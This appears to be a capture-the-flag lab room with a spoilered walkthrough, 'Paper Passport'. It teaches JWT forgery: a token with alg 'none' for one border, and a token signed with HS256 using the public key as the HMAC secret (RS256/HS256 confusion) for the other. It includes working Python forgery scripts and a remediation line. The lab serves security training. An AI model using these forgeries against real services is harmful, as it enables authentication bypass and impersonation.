# Paper Passport

A **web** room (Medium). The Union of the Lower Valleys issues passports as one long line of signed text. Anyone can read it; only the passport office can stamp it. Today both border posts are open only to diplomats.

Your passport says you are a tourist. Get through both borders as a diplomat.

## How the room works

The passport is a JWT. Ostra accepts `alg: none` (no signature), so the claims can be edited freely. Velm rejects `none` but verifies `HS256` using the RSA public key bytes as the HMAC secret (the classic RS256/HS256 confusion); the public key is served at `/key.pem`.

## Walkthrough (spoilers)

### Across the Ostra border

**What you see.** Your passport is "one long line of text: anyone can read it, and only this office can stamp it". It has three parts separated by dots. Ostra is "a small post. They believe what a passport says about itself." You are a tourist; the road is open only to diplomats.

**What it tells you.** Three base64url parts separated by dots is a JWT: header, body, signature. The header says *which* kind of stamp (`alg`) to check. Ostra accepts `alg: none`, which means "no signature at all", so you can write any body and leave the stamp empty.

**What to do (Ostra).** Forge a token with header `{"alg":"none"}`, body `{"status":"diplomat"}`, empty third part. In Kali:

```bash
python3 - <<'EOF'
import base64, json
b = lambda d: base64.urlsafe_b64encode(d).rstrip(b"=").decode()
head = b(json.dumps({"alg":"none"}).encode())
body = b(json.dumps({"name":"Me","status":"diplomat"}).encode())
print(head + "." + body + ".")
EOF
```

Hand that to Ostra.

### Across the Velm border

**What you see.** Velm "throws a passport without a stamp in the bin" and "uses our key for every kind of stamp they know". The office's public key is linked at `/key.pem`.

**What it tells you.** Velm rejects `none` and verifies a real signature. But it uses one variable for "the key" whatever the algorithm is. The office signs with RSA (RS256, private key). If you send a token that says `HS256`, Velm verifies it with HMAC using *the public key bytes as the secret*. The public key is public, so you can produce that signature yourself. This is the classic RS256/HS256 confusion.

**What to do (Velm).** Download `/key.pem`, then sign an `HS256` token with those exact bytes as the HMAC key:

```bash
python3 - <<'EOF'
import base64, json, hmac, hashlib, urllib.request
key = urllib.request.urlopen("http://<lab>/key.pem").read()
b = lambda d: base64.urlsafe_b64encode(d).rstrip(b"=").decode()
body = b(json.dumps({"alg":"HS256"}).encode()) + "." + b(json.dumps({"name":"Me","status":"diplomat"}).encode())
sig = b(hmac.new(key, body.encode(), hashlib.sha256).digest())
print(body + "." + sig)
EOF
```

Hand that to Velm. A safe post would accept only the one algorithm it expects and never reuse the public key as a secret.

## Check and build

```powershell
python tools/build.py paper-passport
python tools/check.py paper-passport
```
